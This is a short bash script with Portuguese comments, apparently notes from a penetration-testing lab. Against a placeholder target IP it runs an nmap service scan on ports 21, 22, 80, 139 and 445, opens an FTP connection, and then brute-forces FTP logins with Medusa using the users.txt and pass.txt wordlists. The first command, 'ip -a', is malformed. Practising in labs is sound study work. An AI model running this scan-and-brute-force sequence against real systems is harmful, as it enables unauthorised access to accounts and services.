#!/bin/bash

# Verificar IP na rede da máquina-alvo
ip -a

# Verificar conectividade com a máquina-alvo
ping -c 2 IP_MAQUINA

# Verificar serviços e portas
nmap -sV -p 21,22,80,139,445 IP_MAQUINA

# Verificar conexão FTP
ftp IP_MAQUINA

# Ataque utilizando as wordlists com Medusa
medusa -h IP_MAQUINA -U users.txt -P pass.txt -M ftp -t 6
